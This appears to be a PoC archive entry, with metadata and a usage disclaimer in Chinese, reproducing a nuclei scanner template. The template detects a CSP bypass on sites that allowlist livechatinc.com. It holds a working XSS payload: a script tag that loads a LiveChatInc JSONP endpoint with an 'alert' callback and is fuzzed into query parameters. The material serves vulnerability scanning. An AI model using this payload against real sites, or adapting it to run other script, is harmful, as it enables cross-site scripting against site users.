---
title: 'livechatinc-api-csp-bypass: Content-Security-Policy Bypass - LiveChatInc API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: LiveChatIncApi
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/livechatinc-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/qB1YTu6bHn8rXgdIjxPoRtgV2G7PWXq3jzLBHAlRAE9VMotoDuA52lsKjlAXZzBa-ElTLnGAZ4mr9w_X5-ZaE18eyH1VRWgJaR2lVUS6BV8FLh8dAqZlCF1NbZ9t-YY
references:
- https://www.livechat.com/help/use-livechat-with-content-security-policy/
- https://github.com/livechat/magento-livechat/issues/35
- https://developers.liveperson.com/content-security-policy.html
- https://www.infobip.com/docs/live-chat/content-security-policy-csp-in-live-chat
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://payatu.com/blog/content-security-policy/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.cobalt.io/blog/csp-and-bypasses
- https://stackoverflow.com/questions/37298608/content-security-policy-the-pages-settings-blocked-the-loading-of-a-resource
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
---

# livechatinc-api-csp-bypass: Content-Security-Policy Bypass - LiveChatInc API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qB1YTu6bHn8rXgdIjxPoRtgV2G7PWXq3jzLBHAlRAE9VMotoDuA52lsKjlAXZzBa-ElTLnGAZ4mr9w_X5-ZaE18eyH1VRWgJaR2lVUS6BV8FLh8dAqZlCF1NbZ9t-YY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：LiveChatIncApi
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: livechatinc-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - LiveChatInc API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,livechatinc-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "livechatinc.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: livechatinc_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.livechatinc.com/v3.6/customer/action/get_dynamic_configuration?license_id=x&url=x&channel_type=code&jsonp=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "livechatinc_api_csp_xss == true"
# digest: 4a0a00473045022100db7f00ebec38f874cc28cf5a879a3a6c0e49e0469b082c32e2c36943859d3127022025cd3d3bd13839cdf083f200edc04d3ef8a2cb2a7663259873cdbab4c5a5ec1a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_livechatinc-api-csp-bypass-content-security-policy-bypass-livechatinc-api.yaml`](../../pocs/2025/2025_livechatinc-api-csp-bypass-content-security-policy-bypass-livechatinc-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/livechatinc-api-csp-bypass.yaml
- https://www.livechat.com/help/use-livechat-with-content-security-policy/
- https://github.com/livechat/magento-livechat/issues/35
- https://developers.liveperson.com/content-security-policy.html
- https://www.infobip.com/docs/live-chat/content-security-policy-csp-in-live-chat
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://payatu.com/blog/content-security-policy/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.cobalt.io/blog/csp-and-bypasses
- https://stackoverflow.com/questions/37298608/content-security-policy-the-pages-settings-blocked-the-loading-of-a-resource
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
